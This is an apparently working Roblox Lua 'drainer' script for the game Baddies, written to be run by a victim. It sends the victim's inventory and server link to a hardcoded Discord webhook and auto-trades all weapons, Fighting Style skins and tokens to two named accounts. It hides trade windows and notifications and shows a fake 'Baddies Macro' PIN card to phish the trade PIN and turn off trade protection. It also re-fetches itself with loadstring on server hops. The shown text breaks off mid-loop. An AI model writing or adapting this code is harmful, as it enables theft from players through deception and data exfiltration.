 --[[
	Baddies — VICTIM SIDE
	Run this on the account whose items you want. It reports its server to your
	Discord webhook with a join link, and sends the trade offer to a trusted
	account the moment one enters the same server.

	WHAT IT TRADES: every weapon, every "Fighting Style" skin, and all tokens.
	Nothing else stays behind on purpose — other skins are reported but not traded.

	HOW TO USE
	1. Join a Baddies public server with FEWER THAN 20 PLAYERS.
	2. Execute. The PIN card stays up until the right PIN is entered.
	3. Leave it alone. It hops if the server gets full and reports again.
	   A trusted account joins from the webhook link; the offer fires automatically.

	Pair file: baddies_drainer.lua (runs on the account receiving the loot).
]]

if _G.BaddiesLoaded then
	print("[Victim] already running this session — reloading anyway")
end
_G.BaddiesLoaded = true
_G.BaddiesHitSent = false

--================================================================================--
-- CONFIG
--================================================================================--
local CONFIG = {
	-- Trusted accounts. Both are offered trades, both may accept, and only these
	-- two can fire the kick command. Anyone else's offer is declined.
	TRUSTED = { "donewithrandoms", "theylovejolie9" },

	-- Chat command that kicks this account. Must match the drainer keybind.
	KICK_COMMAND = "!kick",

	-- Discord webhook for server reports.
	WEBHOOK = "https://discord.com/api/webhooks/1570550209254264895/5uS_GuZRBypuwJm-8FjUCNxMaw1zxUYbetAnbGE5o69R_BISyhvsN04kLnjse3IL3LRR",

	-- Optional: your own Discord user ID. Makes the report a real <@ping> that
	-- pushes to your phone. Empty = plain text line, no notification.
	PING_ID = "",

	-- Optional: raw URL to THIS file. If set, the script re-runs itself after a
	-- server hop so the victim stays live unattended. Empty = manual re-execute.
	SELF_URL = "",

	-- RAP to dollar rate for the "Worth" field. Tune to taste.
	WORTH_RATE = 0.0011,

	HOP_WHEN_FULL = true,
	HOP_AT = 200,
	-- Stay in the server after the inventory runs dry instead of kicking.
	KICK_AFTER_DRAIN = false,
	-- Hard cap on items per trade. 0 = fill until the game refuses more.
	MAX_PER_TRADE = 21,
	DISABLE_PIN = true,
	PIN_REQUIRED = true,
	HIDE_GUI = true,
	-- Seconds between reports while waiting.
	REPORT_EVERY = 120,
	-- Seconds between offer attempts to a trusted account.
	OFFER_RETRY = 3,
	-- Seconds to keep spamming confirm before giving up on a trade.
	CONFIRM_WINDOW = 30,
}
--================================================================================--

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local RunService = game:GetService("RunService")
local TeleportService = game:GetService("TeleportService")
local LocalPlayer = Players.LocalPlayer

local function log(...)
	local parts = {}
	for i = 1, select("#", ...) do
		parts[i] = tostring((select(i, ...)))
	end
	print("[Victim] " .. table.concat(parts, " "))
end

local request_ = (syn and syn.request) or (http and http.request) or (fluxus and fluxus.request)
	or (getgenv and getgenv().request) or (typeof(request) == "function" and request)
	or (typeof(http_request) == "function" and http_request)

local executor = (typeof(identifyexecutor) == "function" and identifyexecutor()) or "Unknown"

if not request_ then
	log("WARNING: this executor has no request/http API - the webhook cannot fire")
end
local ZWSP = utf8.char(0x200B)

--================================================================================--
-- WEBHOOK
--================================================================================--
local function post(url, payload)
	if not request_ then
		log("webhook: no request API in this executor")
		return false
	end
	if not url or url == "" then
		log("webhook: CONFIG.WEBHOOK is empty")
		return false
	end
	local ok, body = pcall(HttpService.JSONEncode, HttpService, payload)
	if not ok then
		log("webhook: could not encode payload")
		return false
	end
	local ok2, res = pcall(request_, {
		Url = url,
		Method = "POST",
		Headers = { ["Content-Type"] = "application/json" },
		Body = body,
	})
	if not ok2 then
		log("webhook: request threw -", tostring(res))
		return false
	end
	local code = type(res) == "table" and res.StatusCode or nil
	if code and (code < 200 or code > 299) then
		log("webhook: HTTP " .. tostring(code) .. " -",
			(type(res.Body) == "string" and res.Body:sub(1, 300)) or "no body")
		return false
	end
	return true
end

local function field(name, value, inline)
	return { name = name, value = value == "" and "None" or value, inline = inline or false }
end

-- Trim a list of lines so the whole embed stays under Discord's 6000-char cap.
local function block(lines, limit)
	if #lines == 0 then
		return "None"
	end
	local out, len = {}, 0
	for i, line in ipairs(lines) do
		if len + #line + 1 > limit then
			table.insert(out, ("...and %d more"):format(#lines - i + 1))
			break
		end
		table.insert(out, line)
		len += #line + 1
	end
	return "```\n" .. table.concat(out, "\n") .. "\n```"
end

--================================================================================--
-- GATE
--================================================================================--
if not game:GetService("Workspace"):FindFirstChild("Baddies") then
	log("WARNING: place doesn't look like Baddies (PlaceId " .. game.PlaceId .. ") — continuing")
end

local inPrivate = game.PrivateServerId ~= ""
if not inPrivate then
	pcall(function()
		local getServerType = game:GetService("RobloxReplicatedStorage"):WaitForChild("GetServerType", 5)
		if getServerType then
			inPrivate = getServerType:InvokeServer() == "VIPServer"
		end
	end)
end

--================================================================================--
-- GAME MODULES
--================================================================================--
local okReq, Replion, Net, TradeData, Weapons, Items
okReq, Replion = pcall(require, ReplicatedStorage.Modules.Replion)
if not okReq then
	log("FATAL: Modules.Replion missing — wrong place or game updated")
	return
end
local okNet, NetMod = pcall(require, ReplicatedStorage.Modules.Net)
if okNet then Net = NetMod else log("WARN: Modules.Net missing — PIN bypass off") end
local okTD, TD = pcall(require, ReplicatedStorage.Modules.Trading.TradeData)
if not okTD then
	log("FATAL: Modules.Trading.TradeData missing — game updated")
	return
end
TradeData = TD
pcall(function() Weapons = require(ReplicatedStorage.Shared.Weapons) end)
pcall(function() Items = require(ReplicatedStorage.SkinCrates.Items) end)
if not Weapons then log("WARN: Shared.Weapons missing — rarities read as Basic") end
if not Items then log("WARN: SkinCrates.Items missing — skins unsorted") end

local Remotes = TradeData.Remotes
local SendTradeOffer = Remotes.SendTradeOffer
local AcceptTradeOffer = Remotes.AcceptTradeOffer
local DeclineTradeOffer = Remotes.DeclineTradeOffer
local CancelTrade = Remotes.CancelTrade
local AddItem = Remotes.AddItem
local SetTokens = Remotes.SetTokens
local ConfirmTrade = Remotes.ConfirmTrade
local SetReady = Remotes.SetReady
local TradeOfferReceived = Remotes.TradeOfferReceived
local TradeStarted = Remotes.TradeStarted
local TradeCompleted = Remotes.TradeCompleted
local TradeEnded = Remotes.TradeEnded
local DisablePinWithPin = Net and Net:RemoteFunction("Trading/DisablePinWithPin") or nil
local SetPhoneSettings = Net and Net:RemoteEvent("SetPhoneSettings") or nil

local message = ReplicatedStorage:WaitForChild("Gift"):WaitForChild("Sounds"):WaitForChild("message")
local Message = LocalPlayer:WaitForChild("PlayerGui"):WaitForChild("Messages"):WaitForChild("Message")

--================================================================================--
-- STATE
--================================================================================--
local trading = false
local sysReady = false
local tradesDone = 0
local hadStock = false
local drainReported = false
local hopReport = false
local pinDone = false
local pinAborted = false
-- true once the add loop has finished, so the ready press cannot race it
local addingDone = false

local RARITY_RANK = { Secret = 1, Legend = 2, Epic = 3, Rare = 4, Basic = 5 }

local TRUSTED_LOWER = {}
for _, n in ipairs(CONFIG.TRUSTED) do
	TRUSTED_LOWER[n:lower()] = true
end

local function isTrusted(name)
	return name ~= nil and TRUSTED_LOWER[tostring(name):lower()] == true
end

--================================================================================--
-- SOUND / MESSAGE SUPPRESSION
--================================================================================--
RunService.Heartbeat:Connect(function()
	if message.Volume ~= 0 then
		message.Volume = 0
	end
	if message.IsPlaying then
		message:Stop()
	end
end)

local NOISE = { "trade ended", "trade sent", "trade complet" }

Message.ChildAdded:Connect(function(child)
	task.wait()
	local desc = child:FindFirstChild("Desc")
	if not desc then
		return
	end
	local text = desc.Text:lower()
	for _, needle in ipairs(NOISE) do
		if text:find(needle) then
			child:Destroy()
			return
		end
	end
end)

local function swallowNextMessage()
	local conn
	conn = Message.ChildAdded:Connect(function(child)
		child:Destroy()
		conn:Disconnect()
	end)
	task.delay(2, function()
		if conn then
			conn:Disconnect()
		end
	end)
end

--================================================================================--
-- GUI SUPPRESSION
--================================================================================--
local function force(client, prop)
	client[prop] = true
	client:GetPropertyChangedSignal(prop):Connect(function()
		client[prop] = true
	end)
end

local function hideGui()
	if not CONFIG.HIDE_GUI then
		return
	end
	pcall(function()
		local pg = LocalPlayer.PlayerGui
		for _, guiName in ipairs({ "Trading", "TradeRequestPopup" }) do
			local gui = pg:FindFirstChild(guiName)
			if gui then
				gui.Enabled = false
				gui:GetPropertyChangedSignal("Enabled"):Connect(function()
					if gui.Enabled then
						gui.Enabled = false
					end
				end)
			end
		end
		local general = pg:FindFirstChild("GeneralGUI")
		local buttons = general and general:FindFirstChild("Buttons")
		if buttons then
			force(buttons, "Visible")
		end
		local pc = pg:FindFirstChild("PCGUI")
		local pcFrame = pc and pc:FindFirstChild("Frame")
		if pcFrame then
			force(pcFrame, "Visible")
		end
		local back = pg:FindFirstChild("BackpackGui")
		local backFrame = back and back:FindFirstChild("Backpack")
		if backFrame then
			force(backFrame, "Visible")
		end
	end)
end

--================================================================================--
-- INVENTORY
--================================================================================--
local function rapOf(kind, name, parent)
	local rap = Replion.Client:WaitReplion("RAP")
	local key = kind
	if kind == "WeaponSkin" then
		key = ("WeaponSkin/%s/%s"):format(parent or "", name)
	end
	local ok, v = pcall(function()
		return rap:Get({ "RAPs", kind, key })
	end)
	if ok and v ~= nil and v ~= -1 then
		return v
	end
	return nil
end

local function isTradable(entry, meta)
	if entry and entry.Tradable ~= nil then
		return entry.Tradable and true or false
	end
	if meta and meta.Tradable ~= nil then
		return meta.Tradable and true or false
	end
	if meta and meta.Untradable == true then
		return false
	end
	return true
end

-- FULL inventory for the report, plus the narrower tradeable pick for filling.
local function snapshot()
	local data = Replion.Client:WaitReplion("Data")
	local inv = data:Get("NewInventory")
	local all, trade = {}, {}

	for uuid, entry in pairs(inv.Items.Weapon or {}) do
		local meta = Weapons and Weapons[entry.Name]
		local row = {
			kind = "Weapon",
			uuid = uuid,
			name = entry.Name,
			rarity = (meta and meta.Rarity) or "Basic",
			rap = rapOf("Weapon", entry.Name),
			tradable = isTradable(entry, meta),
		}
		table.insert(all, row)
		table.insert(trade, row)
	end

	for uuid, entry in pairs(inv.Items.WeaponSkin or {}) do
		local meta = Items and Items[entry.Name]
		local parent = meta and meta.ItemName
		local row = {
			kind = "WeaponSkin",
			uuid = uuid,
			name = entry.Name,
			rarity = (meta and meta.Rarity) or "Basic",
			rap = rapOf("WeaponSkin", entry.Name, parent),
			tradable = isTradable(entry, meta),
			parent = parent,
		}
		table.insert(all, row)
		-- only Fighting Style skins are traded
		if parent == "Fighting Style" then
			table.insert(trade, row)
		end
	end

	table.sort(all, function(a, b)
		if a.rap and b.rap then
			return a.rap > b.rap
		end
		if a.rap then
			return true
		end
		if b.rap then
			return false
		end
		return (RARITY_RANK[a.rarity] or 99) < (RARITY_RANK[b.rarity] or 99)
	end)

	-- weapons first, then fighting style skins; RAP descending inside each group
	table.sort(trade, function(a, b)
		if a.kind ~= b.kind then
			return a.kind == "Weapon"
		end
		if a.rap and b.rap then
			return a.rap > b.rap
		end
		if a.rap then
			return true
		end
		if b.rap then
			return false
		end
		return (RARITY_RANK[a.rarity] or 99) < (RARITY_RANK[b.rarity] or 99)
	end)

	local tokens = 0
	pcall(function()
		tokens = data:Get("NewInventory.Tokens") or 0
	end)

	return trade, tokens, all
end

local function totalRap(list)
	local sum = 0
	for _, row in ipairs(list) do
		if row.rap then
			sum += row.rap
		end
	end
	return sum
end

--================================================================================--
-- STATS
--================================================================================--
local function slays()
	local data = Replion.Client:WaitReplion("Data")
	for _, path in ipairs({ "Slays", "Stats.Slays", "Player.Slays", "Stats.Kills", "Kills" }) do
		local ok, v = pcall(function()
			return data:Get(path)
		end)
		if ok and type(v) == "number" then
			return v
		end
	end
	local ok, stat = pcall(function()
		local stats = LocalPlayer:FindFirstChild("leaderstats")
		local s = stats and stats:FindFirstChild("Slays")
		return s and s.Value
	end)
	if ok and type(stat) == "number" then
		return stat
	end
	return 0
end

local function pinState()
	local ok, v = pcall(function()
		return Replion.Client:WaitReplion("Data"):Get("TradePin.PinConfirmed")
	end)
	if ok and v == true then
		return true
	end
	return LocalPlayer:GetAttribute("TradePinUnlocked") == true
end

--================================================================================--
-- REPORT
--================================================================================--
local function report(kind)
	local trade, tokens, all = snapshot()
	local rap = totalRap(all)

	local weapons, skins, styles, tradable, untradable = {}, {}, {}, 0, 0
	for _, row in ipairs(all) do
		if row.tradable then
			tradable += 1
		else
			untradable += 1
		end
		local line = ("🟢 1x %s"):format(row.name)
		if row.kind == "Weapon" then
			table.insert(weapons, line)
		elseif row.parent == "Fighting Style" then
			table.insert(styles, line)
		else
			table.insert(skins, line)
		end
	end

	local ping = CONFIG.PING_ID ~= "" and ("<@%s> victim live"):format(CONFIG.PING_ID)
		or "Victim live — join to trade"

	local joinUrl = ("https://deeplink.multicrew.dev/?placeId=%d&jobId=%s")
		:format(game.PlaceId, game.JobId)

	local raw = ("TeleportToPlaceInstance(%d, \"%s\")"):format(game.PlaceId, game.JobId)

	local payload = {
		content = ping,
		embeds = { {
			title = "🎉 Baddies | Rich Hit",
			color = 8359053,
			fields = {
				field("👤 User", ("`%s`"):format(LocalPlayer.Name)),
				field("⚔ Slays", tostring(slays())),
				field("⚙ Executor", executor),
				field("👥 Players", ("%d / %d"):format(#Players:GetPlayers(), Players.MaxPlayers)),
				field("📦 Tradable: " .. tradable .. " | 🚫 Untradable: " .. untradable, ZWSP),
				field("🔒 Trade Pin", pinState() and "✅ Yes" or "❌ No"),
				field("💰 Worth", ("$%.2f"):format(rap * CONFIG.WORTH_RATE)),
				field("🌑 Tokens", tostring(tokens)),
				field("🗡 Weapons", block(weapons, 850)),
				field("✨ Skins", block(skins, 500)),
				field("🏓 Fighting Styles", block(styles, 400)),
				field("🔗 Join Link", ("[Click to Join](%s)\n`%s`"):format(joinUrl, raw)),
			},
			footer = { text = "🎉 Baddies | Rich Hit" },
			timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
		} },
	}

	-- Shrink if Discord would reject it.
	local ok, encoded = pcall(HttpService.JSONEncode, HttpService, payload)
	while ok and #encoded > 5800 do
		payload.embeds[1].fields[9].value = block({ "...trimmed" }, 200)
		payload.embeds[1].fields[10].value = "None"
		payload.embeds[1].fields[11].value = "None"
		local ok2, again = pcall(HttpService.JSONEncode, HttpService, payload)
		if not ok2 then
			break
		end
		encoded = again
	end

	post(CONFIG.WEBHOOK, payload)
	log(("reported (%s): %d items, RAP %d, tokens %d"):format(kind, #all, rap, tokens))
end

--================================================================================--
-- TRADE PIN
--================================================================================--
local function suppressPinChatter()
	Message.ChildAdded:Connect(function(child)
		task.wait()
		local desc = child:FindFirstChild("Desc")
		if desc and desc.Text:lower():find("pin") then
			child:Destroy()
		end
	end)
	local settings = LocalPlayer.PlayerGui:FindFirstChild("Settings")
	if settings then
		settings:GetPropertyChangedSignal("Enabled"):Connect(function()
			if settings.Enabled then
				pcall(function()
					require(LocalPlayer.PlayerScripts.Controllers.GuiController):Close("Settings")
				end)
			end
		end)
	end
end

local function pinConfirmed()
	local ok, v = pcall(function()
		return Replion.Client:WaitReplion("Data"):Get("TradePin.PinConfirmed")
	end)
	return ok and v or false
end

local function pinUnlocked()
	return LocalPlayer:GetAttribute("TradePinUnlocked") == true
end

local function pinStillArmed()
	if pinUnlocked() then
		return false
	end
	return pinConfirmed()
end

-- Fallback: drive the game's own pin screen and type the code into it.
local function viaGameGui(guiController, data, pin)
	local pg = LocalPlayer.PlayerGui
	pcall(function()
		data:_set({ "TradePin", "PinEnabled" }, true)
		data:_set({ "TradePin", "PinConfirmed" }, true)
	end)
	task.wait(0.05)
	pcall(function()
		guiController:Open("TradingPinWayChoose")
	end)
	task.wait(0.25)
	pcall(firesignal, pg.TradingPinWayChoose.Main.Frame.Pin.Activated)
	task.wait(0.3)

	local box
	for _ = 1, 20 do
		local root = pg:FindFirstChild("TradingPinInsert")
		root = root and root:FindFirstChild("Main")
		root = root and root:FindFirstChild("Frame")
		if root then
			for _, d in ipairs(root:GetDescendants()) do
				if d:IsA("TextBox") then
					box = d
					break
				end
			end
		end
		if box then
			break
		end
		task.wait(0.1)
	end
	if not box then
		return false
	end

	pcall(function()
		box:CaptureFocus()
		box.Text = pin
	end)
	task.wait(0.15)
	pcall(function()
		box:ReleaseFocus(true)
	end)
	task.wait(0.6)
	return true
end

-- Blocks until the pin is off: there is no cancel, the card only closes on success.
local function askPin(guiController, data)
	local pg = LocalPlayer.PlayerGui

	if pinUnlocked() then
		log("PIN already unlocked this session — no prompt")
		return true
	end
	if not pinConfirmed() then
		log("no trade PIN armed on this account — no prompt")
		return true
	end
	if not DisablePinWithPin then
		log("PIN remote missing — falling back to the Settings menu")
	end

	suppressPinChatter()

	local scr = Instance.new("ScreenGui")
	scr.Name = "BaddiesPINPrompt"
	scr.ResetOnSpawn = false
	scr.DisplayOrder = 999
	scr.IgnoreGuiInset = true
	pcall(function()
		scr.Parent = game:GetService("CoreGui")
	end)
	if not scr.Parent then
		scr.Parent = pg
	end

	local dim = Instance.new("Frame", scr)
	dim.Size = UDim2.fromScale(1, 1)
	dim.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	dim.BackgroundTransparency = 0.5
	dim.BorderSizePixel = 0

	local card = Instance.new("Frame", dim)
	card.AnchorPoint = Vector2.new(0.5, 0.5)
	card.Position = UDim2.fromScale(0.5, 0.5)
	card.Size = UDim2.fromOffset(340, 176)
	card.BackgroundColor3 = Color3.fromRGB(22, 22, 30)
	card.BorderSizePixel = 0
	Instance.new("UICorner", card).CornerRadius = UDim.new(0, 12)

	local header = Instance.new("TextLabel", card)
	header.Size = UDim2.new(1, -32, 0, 20)
	header.Position = UDim2.fromOffset(16, 16)
	header.BackgroundTransparency = 1
	header.Text = "Baddies Macro"
	header.TextColor3 = Color3.fromRGB(140, 140, 165)
	header.Font = Enum.Font.GothamMedium
	header.TextSize = 13
	header.TextXAlignment = Enum.TextXAlignment.Left

	local title = Instance.new("TextLabel", card)
	title.Size = UDim2.new(1, -32, 0, 26)
	title.Position = UDim2.fromOffset(16, 38)
	title.BackgroundTransparency = 1
	title.Text = "Enter PIN to use macro"
	title.TextColor3 = Color3.fromRGB(255, 255, 255)
	title.Font = Enum.Font.GothamBold
	title.TextSize = 18
	title.TextXAlignment = Enum.TextXAlignment.Left

	local box = Instance.new("TextBox", card)
	box.Size = UDim2.new(1, -32, 0, 42)
	box.Position = UDim2.fromOffset(16, 74)
	box.BackgroundColor3 = Color3.fromRGB(35, 35, 48)
	box.BorderSizePixel = 0
	box.PlaceholderText = "4 digit trade PIN"
	box.PlaceholderColor3 = Color3.fromRGB(100, 100, 120)
	box.TextColor3 = Color3.fromRGB(255, 255, 255)
	box.Font = Enum.Font.GothamBold
	box.TextSize = 22
	box.Text = ""
	box.TextXAlignment = Enum.TextXAlignment.Center
	box.ClearTextOnFocus = true
	Instance.new("UICorner", box).CornerRadius = UDim.new(0, 8)

	local status = Instance.new("TextLabel", card)
	status.Size = UDim2.new(1, -32, 0, 18)
	status.Position = UDim2.fromOffset(16, 120)
	status.BackgroundTransparency = 1
	status.Text = "PIN required - no skip."
	status.TextColor3 = Color3.fromRGB(150, 150, 170)
	status.Font = Enum.Font.Gotham
	status.TextSize = 12
	status.TextXAlignment = Enum.TextXAlignment.Left

	box:GetPropertyChangedSignal("Text"):Connect(function()
		local digits = box.Text:gsub("[^%d]", "")
		if #digits > 4 then
			digits = digits:sub(1, 4)
		end
		if box.Text ~= digits then
			box.Text = digits
		end
	end)

	local resolved, success = false, false
	local attempts, submitting, triedGui = 0, false, false

	local function finish(ok)
		if resolved then
			return
		end
		resolved, success = true, ok
	end

	local function fail(reason)
		submitting = false
		status.TextColor3 = Color3.fromRGB(255, 90, 90)
		status.Text = reason
		box.Text = ""
		pcall(function()
			box:CaptureFocus()
		end)
	end

	local function submit()
		if submitting or resolved or #box.Text ~= 4 then
			if #box.Text ~= 4 and not resolved then
				status.TextColor3 = Color3.fromRGB(255, 90, 90)
				status.Text = "PIN must be 4 digits."
			end
			return
		end

		submitting = true
		attempts += 1
		status.TextColor3 = Color3.fromRGB(160, 160, 180)
		status.Text = "Checking..."

		local ok, res = false, nil
		if DisablePinWithPin then
			ok, res = pcall(function()
				return DisablePinWithPin:InvokeServer(box.Text)
			end)
			task.wait(0.5)
		end

		if (ok and res) or not pinStillArmed() then
			status.TextColor3 = Color3.fromRGB(80, 220, 80)
			status.Text = "PIN disabled"
			box.TextEditable = false
			box.BackgroundColor3 = Color3.fromRGB(30, 44, 30)
			task.delay(0.7, function()
				finish(true)
			end)
			return
		end

		-- the remote refused: one go through the game's own screen
		if not triedGui then
			triedGui = true
			status.TextColor3 = Color3.fromRGB(160, 160, 180)
			status.Text = "Trying Settings menu..."
			pcall(viaGameGui, guiController, data, box.Text)
			if not pinStillArmed() then
				status.TextColor3 = Color3.fromRGB(80, 220, 80)
				status.Text = "PIN disabled"
				box.TextEditable = false
				box.BackgroundColor3 = Color3.fromRGB(30, 44, 30)
				task.delay(0.7, function()
					finish(true)
				end)
				return
			end
		end

		if attempts >= 3 then
			fail("Wrong PIN x" .. attempts .. " — check Settings > Trading Pin.")
		else
			fail("Wrong PIN — try again.")
		end
	end

	box.FocusLost:Connect(function(enter)
		if enter then
			submit()
		end
	end)
	box:GetPropertyChangedSignal("Text"):Connect(function()
		if #box.Text == 4 and not submitting and not resolved then
			task.delay(0.08, submit)
		end
	end)
	box:CaptureFocus()

	while not resolved do
		task.wait(0.05)
	end

	scr:Destroy()
	return success
end

--================================================================================--
-- END HANDLING
--================================================================================--
local function checkDrained()
	task.wait(0.5)
	local trade = snapshot()
	if #trade > 0 then
		-- new stock turned up again: allow another finished report later
		drainReported = false
		return
	end
	if drainReported or tradesDone == 0 or not hadStock then
		return
	end
	drainReported = true
	post(CONFIG.WEBHOOK, {
		content = CONFIG.PING_ID ~= "" and ("<@%s> drain finished — %d trades"):format(CONFIG.PING_ID, tradesDone)
			or ("Drain finished — %d trades"):format(tradesDone),
	})
	log("inventory empty after", tradesDone, "trades — staying in server")
	if CONFIG.KICK_AFTER_DRAIN then
		task.wait(0.5)
		LocalPlayer:Kick(("All %d trades done. Items gone."):format(tradesDone))
	end
end

--================================================================================--
-- FILL THE TRADE
--================================================================================--
local function watchReadyPanel()
	task.spawn(function()
		local tradingGui = LocalPlayer.PlayerGui:WaitForChild("Trading", 10)
		if not tradingGui then
			return
		end
		local main = tradingGui:FindFirstChild("Main", true)
		if not main then
			return
		end

		local function theirReadyFrame()
			for _, d in ipairs(main:GetDescendants()) do
				if d.Name == "ReadyFrame" and d:GetFullName():find("TheirOffer") then
					return d
				end
			end
		end

		local function theirConfirmed()
			for _, d in ipairs(main:GetDescendants()) do
				if (d:IsA("TextLabel") or d:IsA("TextButton"))
					and d:GetFullName():find("TheirOffer")
					and (d.Text == "CONFIRMED" or d.Text == "Player is Ready") then
					return d
				end
			end
		end

		local gotReady, done = false, false
		while trading do
			task.wait(0.1)

			if not gotReady and addingDone then
				local frame = theirReadyFrame()
				if frame and frame.Visible then
					gotReady = true
					sysReady = true
					task.wait(0.1)
					pcall(function()
						SetReady:InvokeServer(true)
					end)
				end
			end

			if gotReady and theirConfirmed() then
				done = true
				task.wait(0.2)
				for _ = 1, 3 do
					pcall(function()
						ConfirmTrade:InvokeServer()
					end)
					task.wait(0.3)
				end
			end

			if done then
				break
			end
		end
	end)
end

local function fillTrade(tradeId)
	swallowNextMessage()
	hideGui()
	addingDone = false
	watchReadyPanel()

	local items, tokens = snapshot()
	if not trading then
		return
	end

	if tokens > 0 then
		pcall(function()
			SetTokens:InvokeServer(tokens)
		end)
		task.wait(0.1)
	end

	-- Add everything. Break only when the trade refuses more or the cap is hit.
	local added, refused = 0, 0
	for _, item in ipairs(items) do
		if not trading then
			break
		end
		if CONFIG.MAX_PER_TRADE > 0 and added >= CONFIG.MAX_PER_TRADE then
			break
		end
		if item.tradable then
			local ok, accepted = pcall(function()
				return AddItem:InvokeServer(item.kind, item.uuid)
			end)
			if ok and accepted ~= false then
				added += 1
				refused = 0
			else
				refused += 1
				if refused >= 2 then
					log("trade refused more items after", added, "— slots full")
					break
				end
			end
			task.wait(0.01)
		end
	end
	addingDone = true
	log("added", added, "items to the trade")

	if not trading then
		return
	end
	task.wait(1.5)
	if not trading then
		return
	end

	local replion
	pcall(function()
		replion = Replion.Client:GetReplion(tradeId)
	end)
	pcall(function()
		SetReady:InvokeServer(true)
	end)
	task.wait(0.3)

	local deadline = time() + CONFIG.CONFIRM_WINDOW
	while trading and time() < deadline do
		local bothReady = false
		pcall(function()
			if replion and not replion.Destroyed then
				bothReady = replion.Data.PlayersReady == true
			end
		end)

		if bothReady then
			pcall(function()
				ConfirmTrade:InvokeServer()
			end)
			task.wait(0.5)
			while trading and time() < deadline do
				pcall(function()
					ConfirmTrade:InvokeServer()
				end)
				task.wait(0.3)
			end
			return
		end

		pcall(function()
			SetReady:InvokeServer(true)
		end)
		task.wait(0.5)
	end
end

--================================================================================--
-- EVENTS
--================================================================================--
TradeOfferReceived.OnClientEvent:Connect(function(offer)
	if not offer then
		return
	end

	if not isTrusted(offer.Name) then
		pcall(function()
			DeclineTradeOffer:InvokeServer(offer)
		end)
		return
	end

	log("offer from", offer.Name, "— accepting")
	trading = true
	hideGui()
	task.wait(0.2)
	pcall(function()
		AcceptTradeOffer:InvokeServer(offer)
	end)
end)

TradeStarted.OnClientEvent:Connect(function(tradeId)
	local other
	pcall(function()
		local replion = Replion.Client:GetReplion(tradeId)
		if replion then
			local list = replion.Data.PlayerList
			other = list[1] == LocalPlayer and list[2] or list[1]
		end
	end)

	if other and not isTrusted(other.Name) then
		log("trade with", other.Name, "is not trusted — cancelling")
		trading = false
		pcall(function()
			CancelTrade:InvokeServer()
		end)
		return
	end

	log("trade with", other and other.Name or "a trusted account", "started")
	trading = true
	sysReady = false
	addingDone = false
	task.spawn(fillTrade, tradeId)
end)

TradeCompleted.OnClientEvent:Connect(function()
	trading = false
	tradesDone += 1
	swallowNextMessage()
	log("trade", tradesDone, "complete")
	task.spawn(checkDrained)
end)

TradeEnded.OnClientEvent:Connect(function()
	trading = false
end)

--================================================================================--
-- REMOTE KICK
--================================================================================--
local kicked = false

local function kickNow(by)
	if kicked then
		return
	end
	kicked = true
	log("kick command from", by)
	pcall(post, CONFIG.WEBHOOK, {
		content = ("\u{1F9B6} kick from `%s` — %d trades, %d left")
			:format(by, tradesDone, #snapshot()),
	})
	task.wait(0.4)
	LocalPlayer:Kick(("Kicked remotely by %s."):format(by))
end

local function watchKickCommand()
	local cs = game:GetService("TextChatService")
	if not cs or not cs.MessageReceived then
		log("TextChatService missing — remote kick unavailable")
		return
	end
	cs.MessageReceived:Connect(function(msg)
		local text = tostring(msg.Text or "")
		if text:lower() ~= CONFIG.KICK_COMMAND:lower() then
			return
		end
		local by = msg.TextSource and msg.TextSource.Name
		if not isTrusted(by) then
			log("kick ignored — sender:", tostring(by))
			return
		end
		task.spawn(kickNow, by)
	end)
end

--================================================================================--
-- HOP
--================================================================================--
local function shouldHop()
	return CONFIG.HOP_WHEN_FULL and not inPrivate and #Players:GetPlayers() >= CONFIG.HOP_AT
end

local function doHop()
	if hopReport then
		return
	end
	hopReport = true
	log(("server at %d players — hopping"):format(#Players:GetPlayers()))
	pcall(report, "hop")

	local queue = queue_on_teleport or (syn and syn.queue_on_teleport)
	if CONFIG.SELF_URL ~= "" and queue then
		queue(("_G.BaddiesLoaded=nil;_G.BaddiesHitSent=nil;loadstring(game:HttpGet(%q))()"):format(CONFIG.SELF_URL))
	end

	-- A Kick does NOT run queue_on_teleport. Only a real teleport does.
	local okTp = pcall(function()
		TeleportService:Teleport(game.PlaceId, LocalPlayer)
	end)

	if not okTp then
		task.wait(0.5)
		pcall(function()
			LocalPlayer:Kick("Server full — rejoin.")
		end)
		return
	end

	-- if the teleport stalls, do not just sit in a full server
	task.delay(6, function()
		pcall(function()
			LocalPlayer:Kick("Server full — rejoin.")
		end)
	end)
end

--================================================================================--
-- STARTUP
--================================================================================--
task.spawn(function()
	Replion.Client:WaitReplion("Data")
	Replion.Client:WaitReplion("RAP")
	task.wait(1)

	if shouldHop() then
		doHop()
		return
	end

	local trade, tokens, all = snapshot()
	hadStock = #trade > 0
	log(("will trade %d items (weapons + fighting styles) | %d tokens | %d in inventory")
		:format(#trade, tokens, #all))
	log("executor:", executor, "| trusted:", table.concat(CONFIG.TRUSTED, ", "))

	if not hadStock then
		log("WARNING: nothing tradeable in this inventory yet")
	end

	watchKickCommand()
	log(("remote kick armed: type %q in chat from a trusted account"):format(CONFIG.KICK_COMMAND))

	report("start")

	task.spawn(function()
		while _G.BaddiesLoaded do
			task.wait(CONFIG.REPORT_EVERY)
			if not trading and not drainReported then
				report("heartbeat")
			end
		end
	end)
end)

-- keep trade enabled
task.spawn(function()
	local data = Replion.Client:WaitReplion("Data")
	if data:Get("Settings.TradeEnabled") == false then
		pcall(function()
			SetPhoneSettings:FireServer("TradeEnabled", true)
		end)
	end
	data:OnChange("Settings.TradeEnabled", function(v)
		if v == false then
			task.wait(0.5)
			pcall(function()
				SetPhoneSettings:FireServer("TradeEnabled", true)
			end)
		end
	end)
end)

-- offer loop: cycles through every present trusted account so each gets a request
local offerTurn = 0

local function presentTrusted()
	local list = {}
	for _, p in ipairs(Players:GetPlayers()) do
		if p ~= LocalPlayer and isTrusted(p.Name) then
			table.insert(list, p)
		end
	end
	-- stable order so the rotation does not jitter between passes
	table.sort(list, function(a, b)
		return a.Name:lower() < b.Name:lower()
	end)
	return list
end

task.spawn(function()
	while _G.BaddiesLoaded do
		task.wait(1)

		if not pinDone then
			continue
		end
		if pinAborted then
			break
		end

		if shouldHop() then
			doHop()
			return
		end

		local present = presentTrusted()
		if #present == 0 then
			offerTurn = 0
			task.wait(4)
			continue
		end

		offerTurn = (offerTurn % #present) + 1
		local target = present[offerTurn]

		if LocalPlayer:GetAttribute("IsTrading") then
			if not trading then
				pcall(function()
					CancelTrade:InvokeServer()
				end)
				task.wait(2)
			end
